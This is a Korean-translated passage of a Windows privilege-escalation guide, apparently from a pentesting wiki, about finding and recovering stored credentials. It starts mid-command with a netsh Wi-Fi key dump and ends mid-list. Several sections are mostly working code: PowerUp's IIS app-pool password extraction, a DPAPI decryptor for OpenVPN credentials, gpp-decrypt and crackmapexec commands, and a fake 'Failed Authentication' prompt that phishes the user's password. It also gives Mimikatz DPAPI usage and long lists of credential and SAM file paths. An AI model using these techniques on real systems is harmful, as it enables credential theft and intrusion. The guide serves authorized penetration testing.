cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>저장된 RDP 연결

다음 위치`HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
및 `HKCU\Software\Microsoft\Terminal Server Client\Servers\`에서 찾을 수 있습니다.

### <span class="translation-source-anchor" id="recently-run-commands"></span>최근 실행한 명령

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**원격 데스크톱 자격 증명 관리자**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

적절한 `/masterkey`와 함께 **Mimikatz**의 `dpapi::rdg` 모듈을 사용하여 **모든 .rdg 파일을 복호화할 수 있습니다**\
Mimikatz의 `sekurlsa::dpapi` 모듈을 사용하면 메모리에서 **여러 DPAPI 마스터 키를 추출할 수 있습니다**

**mRemoteNG는 다른 연결 저장소를 사용합니다.** `%APPDATA%\mRemoteNG` 및 사용자 문서 폴더에서 읽을 수 있는 XML을 살펴보세요. 여기에는 `config.xml`과 같은 일반적인 이름의 파일도 포함됩니다. XML 파일을 자격 증명 단서로 간주하기 전에 연결 스키마와 암호화된 `Password` 속성을 확인하세요. 저장된 값은 DPAPI/RDCMan 암호가 아닙니다. 복구 가능 여부는 파일의 암호화 설정과 사용자 지정 마스터 암호 사용 여부에 따라 달라집니다. 광범위하게 열거할 때는 암호화된 값을 출력하지 마세요.

**Remote Desktop Plus 프로필 내보내기 파일**도 사용자 디렉터리나 공유 관리 폴더에서 읽을 수 있는 경우가 있습니다. 이전 형식의 `profiles.xml` 내보내기 파일에는 `Data/Profile` 항목과 `ProfileName`, `Password`, `Secure` 요소가 있습니다. 비어 있지 않은 암호 요소는 출력하거나 평문이라고 단정하지 말고 자격 증명 단서로 취급하세요. [공급업체 설명](https://www.donkz.nl/)에 따르면 프로필 보호는 생성 계정 및 컴퓨터에 연결될 수 있고, 더 느슨하게 설정될 수도 있습니다. 이를 신뢰하기 전에 파일의 출처와 복구 조건을 확인하세요.

### <span class="translation-source-anchor" id="sticky-notes"></span>스티커 메모

사람들은 흔히 Windows 워크스테이션의 스티커 메모 앱을 사용해 **암호를 저장**하고 기타 정보도 저장하면서, 이것이 데이터베이스 파일이라는 사실은 모릅니다. 이 파일은 `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`에 있으며, 검색하고 살펴볼 가치가 언제나 있습니다.

사람들은 스티커 메모 앱에 암호와 기타 정보를 저장하기도 합니다. Microsoft 패키지형 스티커 메모 앱은 일반적으로 `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`에 메모를 저장합니다. 이전 앱이나 다른 앱은 LevelDB를 포함해 사용자 프로필 내 다른 저장소를 사용할 수 있습니다. 누락된 SQLite 파일을 메모가 없다는 뜻으로 간주하기 전에 설치된 앱과 저장 형식을 확인하세요.

스티커 메모에서 SQLite 쓰기 미리 로그를 사용한다면 `plum.sqlite`만 복사할 경우 최근에 커밋된 메모가 누락될 수 있습니다. 일관된 데이터베이스 복사본에 해당하는 `plum.sqlite-wal`을 함께 보관하고, 사용 가능한 경우 `plum.sqlite-shm`도 포함하세요. 공유 메모리 인덱스는 다시 만들 수 있지만 WAL은 데이터베이스의 영구 상태에 포함됩니다. [SQLite의 WAL 문서](https://www.sqlite.org/wal.html)를 참조하세요. 계정 이름이나 암호가 포함된 메모는 자격 증명 단서일 뿐입니다. 계정, 허용된 액세스 권한, 암호 재사용 여부는 각각 별도로 확인하세요. 암호화된 암호 관리자 레코드가 더 높은 권한의 로그인 정보를 입증하려면 실제 복호화 키와 애플리케이션별 해석이 추가로 필요합니다.

### AppCmd.exe

**AppCmd.exe에서 암호를 복구하려면 관리자 권한이 있어야 하며 무결성 수준이 높음으로 실행해야 합니다.**\
**AppCmd.exe**는 `%systemroot%\system32\inetsrv\` 디렉터리에 있습니다.\
이 파일이 존재한다면 일부 **자격 증명**이 구성되어 있고 **복구할** 수 있습니다.

이 코드는 [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1)에서 가져왔습니다:

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

`C:\Windows\CCM\SCClient.exe`이 있는지 확인하세요.\
설치 프로그램은 **SYSTEM 권한으로 실행되며**, 많은 설치 프로그램이 **DLL 사이드로딩에 취약합니다(정보 출처:** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>파일 및 레지스트리(자격 증명)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>지원 도구의 레지스트리에 남아 있는 자격 증명 흔적

일부 구형 원격 지원 프로그램 설치본은 고정된 애플리케이션 레지스트리 키 아래에 비밀번호 관련 값 이름을 남겨 둡니다. 예를 들어, [공급업체의 레지스트리 키 설명](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988)에 따르면 TeamViewer의 `SecurityPasswordAES`는 9 이전 버전에서 구성된 고정 세션 비밀번호를 식별했습니다. 값 이름의 표식은 검토를 위한 단서일 뿐입니다. 자격 증명을 평가하기 전에 설치된 버전, 읽을 수 있는 값 데이터, 형식 및 현재 인증 동작을 확인하세요. 원격 지원 비밀번호를 더 높은 권한의 Windows 계정에 사용하려면 실제로 비밀번호를 재사용하고 해당 계정에 대한 권한이 있어야 합니다. 일반적인 열거 출력에 암호문이나 복구된 비밀번호를 포함하지 마세요.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>시트가 보호된 공유 스프레드시트

읽을 수 있는 공유 통합 문서에 계정 데이터가 있을 것으로 의심되는 경우, **파일 암호화**와 워크시트 보호 또는 숨겨진 열을 구분하세요. [Microsoft에 따르면](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) 워크시트 보호는 편집을 제어하는 기능이지 보안 기능이 아닙니다. 워크시트 보호만으로 통합 문서의 내용이 암호화되었다고 볼 수는 없습니다. 승인된 관련 파일만 검토하고, 광범위한 열거 과정에서 잠재적 비밀 정보를 출력하지 마세요. 읽을 수 있는 `.xlsx` 경로, 보호된 시트 또는 숨겨진 열만으로는 자격 증명이 존재한다거나 어떤 계정의 권한이 더 높다고 입증되지 않습니다. 실제 데이터와 현재 계정 권한을 별도로 확인하세요.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>CI 서버에 남아 있는 변경 패치

CI 서버는 빌드가 끝난 후에도 제출된 소스 변경 사항을 데이터 디렉터리에 보관할 수 있습니다. [TeamCity 문서에서는](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes`를 원격 실행 변경 사항의 저장 위치로 설명합니다. 데이터 디렉터리는 설정할 수 있으며 반드시 `ProgramData` 아래에 있는 것은 아닙니다. 읽을 수 있는 패치에는 제거되거나 추가된 자격 증명 파일, 암호화 키 또는 둘 다를 사용하는 스크립트에 대한 참조가 남아 있을 수 있습니다. 예를 들어 PowerShell의 `ConvertTo-SecureString -Key` 작업 흐름에는 암호화된 문자열뿐 아니라 AES 키도 필요합니다. [Microsoft 문서에 따르면](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) 키는 별도로 제공해야 합니다. 먼저 액세스할 수 있는 패치 이름만 검토한 다음, 승인된 범위 내에서 관련 내용을 확인하되 일반적인 열거 출력에 비밀 정보를 표시하지 마세요. 패치 경로, 암호화된 값 또는 키 참조만으로는 유효한 자격 증명이나 더 높은 권한의 액세스가 입증되지 않습니다. 데이터 디렉터리의 ACL을 제한하고 빌드 변경 사항에 비밀 정보를 커밋하지 마세요.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>사용자 지정 로컬 관리자 암호 교체

직접 만든 암호 교체 도구는 암호화된 로컬 관리자 암호를 로컬 서비스에 저장하면서, 데이터 저장소 자격 증명은 읽을 수 있는 `.env` 파일이나 업데이트 프로그램 바이너리 옆에 보관할 수 있습니다. 업데이트 프로그램의 예약 작업, 계정, 구성 파일 ACL, 리스너, 데이터 저장소 권한을 함께 검토하세요. 루프백 전용 데이터 저장소도 유효한 자격 증명을 보유한 로컬 사용자가 접근할 수 있지만, 인증만으로 관련 레코드를 읽을 권한이 입증되는 것은 아닙니다. 암호화 시드나 키 자료를 암호문 옆에서 찾을 수 있다면, 암호화를 신뢰하기 전에 정확한 키 파생 방식을 검토하세요. 노출된 시드에서 Go의 [`math/rand`](https://pkg.go.dev/math/rand)를 사용해 AES 키를 결정론적으로 파생하는 방식은 해당 암호를 보호하는 데 적합하지 않습니다. Go 문서에서도 이 패키지는 보안에 민감한 난수 생성에 부적절하다고 설명합니다. 복구된 암호를 권한 상승 경로로 간주하기 전에, 그 암호가 현재 유효하고 로컬 Administrators 그룹 계정에 속하는지 확인하세요. 예약 작업, `.env` 경로 또는 암호화된 데이터만으로는 이러한 조건 중 어느 것도 입증되지 않습니다. 일상적인 열거 결과에 암호와 키 자료를 포함하지 마세요.

관리형 로컬 관리자 암호에는 [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview)를 사용하세요. 디렉터리 또는 Entra 기반 저장소와 접근 제어는 사용자 지정 로컬 데이터 저장소와는 별개입니다. 마찬가지로, 인증된 데이터 저장소 사용자가 특정 인덱스를 읽을 수 있는지는 [Elasticsearch 역할](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/)에 따라 결정됩니다.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java 서버 플러그인 아카이브와 자격 증명 재사용

일부 Java 서버 플러그인은 서버의 `plugins` 디렉터리에 JAR 아카이브로 배포됩니다. 읽을 수 있는 사용자 지정 플러그인에는 서비스 자격 증명이 포함된 구성이나 바이트코드가 들어 있을 수 있습니다. 권한이 있는 경우에만 아카이브를 검토하고, 복구한 비밀 정보를 일상적인 열거 결과에 포함하지 마세요. 플러그인 경로만으로 비밀 정보의 존재가 입증되지는 않습니다. 복구한 서비스 암호가 더 높은 권한으로 이어지려면 더 높은 권한의 계정에도 유효해야 합니다. 관련 파일 ACL을 확인하고 재사용된 자격 증명을 서로 다른 비밀 정보로 교체하세요. 디렉터리 구조는 [PaperMC의 플러그인 설치 가이드](https://docs.papermc.io/paper/adding-plugins/)를, 아카이브 내용은 [Oracle의 JAR 문서](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html)를 참조하세요.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Openfire 내장 데이터베이스 자격 증명

내장 데이터베이스를 사용하는 Openfire 설치에서는 `openfire.script`가 `Openfire\embedded-db` 아래에 저장될 수 있습니다. 현재 계정으로 파일을 읽을 수 있다면 `OFUSER` 레코드와 `passwordKey` 속성을 함께 검토하세요. Openfire의 [사용자 공급자 문서](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html)에 따르면 암호는 평문으로 저장하거나 해당 속성에 보관된 키로 암호화할 수 있습니다. 복구한 암호가 권한 상승에 의미가 있으려면 더 높은 권한을 가진 사용자에게 여전히 유효해야 합니다. 파일 이름만으로는 파일 읽기 권한이나 자격 증명 재사용 여부가 입증되지 않습니다. 경로는 인벤토리 확인용 단서이므로, 일반적인 열거 출력에 데이터베이스 콘텐츠와 자격 증명을 포함하지 마세요.

별도의 `Openfire\conf\openfire.xml` 파일에는 외부 데이터베이스를 사용하더라도 관리 콘솔에 설정된 포트와 바인딩 인터페이스가 노출될 수 있습니다. Openfire는 일반적으로 관리 콘솔을 루프백에 바인딩합니다. 그래도 리스너가 실행 중이라면 로컬 계정으로 해당 주소에 접속할 수 있습니다. 실제 리스너, 허가된 관리자 역할, 플러그인 업로드 정책, Openfire 서비스 ID를 함께 확인하세요. 플러그인을 설치할 수 있는 관리자는 서비스 컨텍스트에서 플러그인 코드를 실행하게 할 수 있습니다. 서비스가 LocalSystem으로 실행되는 경우 이 권한은 매우 높을 수 있습니다. 일치하는 계정 암호나 읽을 수 있는 구성 경로만으로는 관리 콘솔에 접근할 수 있거나 코드를 실행할 수 있다는 점이 입증되지 않습니다. 공급업체의 [설치 및 플러그인 관리 가이드](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html)와 [플러그인 업로드 API 속성](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html)을 참조하세요.

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>포렌식 관리 서버 구성

Velociraptor 서버 구성 파일(일반적으로 `server.config.yaml`로 명명됨)에는 내부 CA의 `CA.private_key`가 포함될 수 있습니다. 권한이 낮은 사용자가 해당 키를 읽을 수 있다면 API 클라이언트 인증서를 발급할 수 있을지도 모릅니다. 이로 인해 더 높은 권한을 얻을 수 있는지는 서버 사용자 역할, API 접근성, 그리고 서버나 대상 에이전트가 실행되는 ID에 따라 달라집니다. 클라이언트 구성에는 다른 자료가 포함되어 있습니다. 클라이언트 구성을 찾았다고 해서 서버 CA에 접근할 수 있다는 뜻은 아닙니다. 일부 배포 환경에서는 CA 개인 키를 오프라인으로 보관하므로, 서버 구성을 읽을 수 있더라도 서명 키가 없을 수 있습니다.

Windows 서버에서는 설치 디렉터리에 있는 **서버** 구성 파일과 보호된 백업 사본의 ACL을 확인하세요. 가능한 위치 중 하나는 `%ProgramFiles%\VelociraptorServer\server.config.yaml`입니다. 서비스에 설정된 경로가 이와 다르면 해당 경로를 사용하세요. 현재 ID로 파일을 읽을 수 있는지, 그리고 `CA.private_key`가 실제로 포함되어 있는지 확인하세요. 개인 키를 로그나 열거 출력에 표시하지 마세요. 공급업체의 `config api_client` 워크플로는 CA 키를 사용해 클라이언트 인증서를 발급하지만, 유효한 서버 측 역할도 필요합니다. 역할을 만들거나 변경하려면 데이터 저장소에 대한 쓰기 권한 또는 재시작이 필요할 수 있습니다. 기존의 권한이 높은 서버 ID를 이용하면 이러한 쓰기 작업이 불가능한 경우에도 접근 경로가 생길 수 있습니다. 실행 권한이 있는 API 쿼리는 관련 서버 또는 에이전트 컨텍스트에서 실행되며, 해당 권한은 매우 높을 수 있습니다.

서버 구성 파일과 백업은 제한적인 ACL로 보호하고, 가능하면 CA 서명 키를 오프라인으로 보관하며, API 역할과 리스너 접근을 제한하세요. [Velociraptor API 문서](https://docs.velociraptor.app/docs/server_automation/server_api/)와 [보안 구성 지침](https://docs.velociraptor.app/docs/deployment/security/)을 참조하세요.

### <span class="translation-source-anchor" id="putty-creds"></span>PuTTY 자격 증명

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY는 별도의 세션 관리자입니다. 기본 암호화 저장소는 `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`에 있을 수 있으며, 내보낸 세션 백업의 이름은 `sessions-backup.dat`일 수 있고 다른 위치에 저장될 수도 있습니다. [SolarWinds의 내보내기 안내서](https://thwack.solarwinds.com/discussion/comment/115591)에 따르면 내보낸 파일은 암호로 암호화되며 세션, 키, 스크립트, 태그 및 관계 정보를 포함할 수 있습니다. 관련 [지원 포럼](https://thwack.solarwinds.com/discussion/4520/saved-session-lost)에서는 기본 저장소 위치를 안내합니다. 먼저 파일 권한과 경로를 확인하세요. 파일을 찾았다고 해서 해당 파일의 암호를 알 수 있는 것은 아니며, 저장된 자격 증명이 여전히 유효하거나 더 높은 권한을 가진다는 뜻도 아닙니다.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>PuTTY SSH 호스트 키

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>레지스트리의 SSH 키

SSH 개인 키는 `HKCU\Software\OpenSSH\Agent\Keys` 레지스트리 키에 저장될 수 있으므로, 그 안에 흥미로운 항목이 있는지 확인하세요:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

해당 경로에서 항목을 찾았다면 저장된 SSH 키일 가능성이 높습니다. 암호화된 상태로 저장되지만 [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract)를 사용하면 쉽게 복호화할 수 있습니다.\
이 기법에 관한 자세한 정보는 여기에서 확인할 수 있습니다: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

`ssh-agent` 서비스가 실행되고 있지 않으며 부팅 시 자동으로 시작되도록 하려면 다음을 실행하세요:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> 이 기법은 더 이상 유효하지 않은 것 같습니다. SSH 키를 몇 개 생성하고 `ssh-add`로 추가한 다음, SSH를 통해 컴퓨터에 로그인해 보았습니다. 레지스트리 HKCU\Software\OpenSSH\Agent\Keys가 존재하지 않으며, 비대칭 키 인증 중에 `dpapi.dll`이 사용되는 것을 procmon으로 확인할 수 없었습니다.

### <span class="translation-source-anchor" id="unattended-files"></span>무인 설치 파일

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

다음 **metasploit** 모듈을 사용해 이러한 파일을 검색할 수도 있습니다: _post/windows/gather/enum_unattend_

예시 내용:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>SAM 및 SYSTEM 백업

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

읽을 수 있는 Windows 이미징(`.wim`) 백업 파일에는 오프라인 `SAM`, `SECURITY` 및 `SYSTEM` 하이브도 들어 있을 수 있습니다. 로컬에서 접근할 수 있는 백업 또는 이미지 디렉터리를 우선 확인하고, 압축을 풀기 전에 이미지의 **멤버 이름**을 살펴보세요. `.wim` 파일 이름만으로 하이브가 노출되었다고 단정할 수는 없으며, 일반적인 `install.wim`, `boot.wim` 및 복구 이미지는 흔히 잘못된 단서가 됩니다. SMB 공유는 별도의 접근 경로이므로, 해당 공유가 범위에 포함된 경우에만 확인해야 합니다. Microsoft의 [Windows 이미지 지침](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images)과 [레지스트리 하이브 파일 참조](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives)를 참고하세요.

### <span class="translation-source-anchor" id="cloud-credentials"></span>클라우드 자격 증명

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee 사이트 목록.xml

**SiteList.xml**이라는 파일을 검색하세요.

### <span class="translation-source-anchor" id="cached-gpp-password"></span>캐시된 GPP 암호

이전에는 그룹 정책 기본 설정(GPP)을 통해 여러 컴퓨터에 사용자 지정 로컬 관리자 계정을 배포하는 기능을 사용할 수 있었습니다. 하지만 이 방법에는 심각한 보안 결함이 있었습니다. 첫째, SYSVOL에 XML 파일로 저장된 그룹 정책 개체(GPO)는 도메인 사용자라면 누구나 액세스할 수 있었습니다. 둘째, 공개적으로 문서화된 기본 키를 사용해 AES256으로 암호화된 이러한 GPP의 암호는 인증된 사용자라면 누구나 복호화할 수 있었습니다. 이로 인해 사용자가 더 높은 권한을 얻을 수 있는 심각한 위험이 발생했습니다.

이러한 위험을 줄이기 위해 비어 있지 않은 "cpassword" 필드가 포함된 GPP 캐시 파일을 로컬에서 검색하는 함수를 개발했습니다. 이러한 파일을 찾으면 함수가 암호를 복호화하고 사용자 지정 PowerShell 개체를 반환합니다. 이 개체에는 GPP 및 파일 위치에 관한 세부 정보가 포함되어 있어 이 보안 취약점을 식별하고 해결하는 데 도움이 됩니다.

`C:\ProgramData\Microsoft\Group Policy\history` 또는 _**C:\Documents 및 Settings\All Users\Application Data\Microsoft\Group Policy\history** (Windows Vista 이전)_ 에서 다음 파일을 검색하세요:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**cPassword를 복호화하려면:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

crackmapexec을 사용해 암호 가져오기:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS 웹 구성

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

자격 증명이 포함된 web.config 예시:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>IIS 웹 루트의 백업 아카이브

서비스되는 웹 루트에 직접 저장된 오래된 ZIP 백업에는 이전 구성 파일과 재사용 가능한 자격 증명이 노출되어 있을 수 있습니다. 노출된 것으로 판단하기 전에 사이트에 설정된 실제 경로와 해당 아카이브가 HTTP를 통해 실제로 접근 가능한지 확인하세요. 기본 `C:\inetpub\wwwroot` 경로는 후보일 뿐입니다. 아카이브를 열지 않고도 간단한 로컬 목록을 만들어 파일 이름과 크기를 확인할 수 있습니다:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

아카이브 이름만으로는 그 안에 비밀 정보가 들어 있거나, 복구한 자격 증명으로 더 높은 권한을 얻을 수 있다고 단정할 수 없습니다.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN 자격 증명

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>로그

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>자격 증명 요청

사용자가 알 수 있다고 생각되면 언제든지 **사용자에게 본인의 자격 증명이나 다른 사용자의 자격 증명을 입력해 달라고 요청할 수 있습니다** (단, 클라이언트에게 직접 **자격 증명**을 **요청**하는 것은 매우 **위험합니다**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**자격 증명이 포함될 수 있는 파일 이름**

이전에 **일반 텍스트** 또는 **Base64**로 **암호**를 포함했던 것으로 알려진 파일

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
